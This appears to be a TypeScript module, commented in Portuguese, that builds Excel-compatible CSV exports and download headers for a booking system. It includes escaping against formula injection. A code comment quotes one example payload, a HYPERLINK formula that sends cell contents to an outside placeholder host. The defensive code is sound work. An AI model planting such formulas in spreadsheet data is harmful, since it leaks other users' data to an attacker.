/**
 * Exportação para planilha.
 *
 * Não existia nenhuma exportação no sistema: contador e proprietário recebiam
 * dado copiado à mão da tela, o que além de dar trabalho produz erro silencioso
 * (uma linha esquecida numa seleção não aparece em lugar nenhum).
 *
 * É CSV, e não .xlsx, de propósito: o Excel abre, o Google Sheets abre, o
 * contador abre, e não há biblioteca nova no servidor para manter.
 *
 * Duas escolhas que fazem o arquivo abrir certo no Excel em português, e que
 * são a diferença entre uma planilha pronta e uma coluna só de lixo:
 *
 * · separador PONTO E VÍRGULA. O Excel em pt-BR espera isso, porque a vírgula
 *   já é o separador decimal;
 * · BOM de UTF-8 na frente. Sem ele o Excel lê o arquivo como ANSI e "Itanhaém"
 *   vira "ItanhaÃ©m".
 *
 * Número vai com vírgula decimal e sem separador de milhar: é o que o Excel em
 * pt-BR entende como número, e não como texto.
 */

export const BOM = "﻿";
export const SEPARADOR = ";";

export type ValorCsv = string | number | boolean | Date | null | undefined;

export interface ColunaCsv<T> {
  cabecalho: string;
  valor: (linha: T) => ValorCsv;
  /** Dinheiro e número decimal: vírgula decimal, sem milhar. */
  numero?: boolean;
}

/**
 * Protege a célula.
 *
 * O escape de aspas é o de sempre. O apóstrofo na frente de `=`, `+`, `-`, `@`
 * e tab não é: é contra injeção de fórmula. Uma reserva no nome de
 * `=HYPERLINK("http://sítio/?x="&A1)` viraria fórmula ativa na planilha do
 * contador, e o nome do hóspede é digitado num formulário público.
 */
export function celula(valor: ValorCsv, numero = false): string {
  if (valor === null || valor === undefined) return "";
  if (valor instanceof Date) {
    // Data de calendário em UTC: é como o sistema guarda, e é o dia certo.
    return Number.isNaN(valor.getTime())
      ? ""
      : valor.toLocaleDateString("pt-BR", { timeZone: "UTC", day: "2-digit", month: "2-digit", year: "numeric" });
  }
  if (typeof valor === "boolean") return valor ? "Sim" : "Não";
  if (typeof valor === "number") {
    if (!Number.isFinite(valor)) return "";
    return numero ? valor.toFixed(2).replace(".", ",") : String(valor);
  }

  let texto = String(valor);
  if (/^[=+\-@\t\r]/.test(texto)) texto = "'" + texto;
  if (texto.includes('"') || texto.includes(SEPARADOR) || /[\n\r]/.test(texto)) {
    texto = '"' + texto.replace(/"/g, '""') + '"';
  }
  return texto;
}

/** Monta o arquivo inteiro. */
export function montarCsv<T>(linhas: T[], colunas: ColunaCsv<T>[]): string {
  const cabecalho = colunas.map(coluna => celula(coluna.cabecalho)).join(SEPARADOR);
  const corpo = linhas.map(linha =>
    colunas.map(coluna => celula(coluna.valor(linha), coluna.numero)).join(SEPARADOR));
  // \r\n porque é o que o Excel espera em arquivo de texto.
  return BOM + [cabecalho, ...corpo].join("\r\n") + "\r\n";
}

/** Nome de arquivo seguro, com a data no fim para não sobrescrever o anterior. */
export function nomeDoArquivo(base: string, de?: string | null, ate?: string | null): string {
  const limpo = base.toLowerCase().normalize("NFD").replace(/[̀-ͯ]/g, "").replace(/[^a-z0-9]+/g, "-");
  const periodo = de && ate ? `-${de}-a-${ate}` : de ? `-${de}` : "";
  return `${limpo}${periodo}.csv`;
}

/** Cabeçalhos da resposta para o navegador baixar o arquivo. */
export function cabecalhosCsv(nome: string): Record<string, string> {
  return {
    // text/csv com charset explícito: alguns navegadores abrem em vez de baixar
    // sem o Content-Disposition, e sem o charset o acento quebra.
    "Content-Type": "text/csv; charset=utf-8",
    "Content-Disposition": `attachment; filename="${nome.replace(/[^\w.-]/g, "_")}"`,
    "Cache-Control": "private, no-store",
  };
}
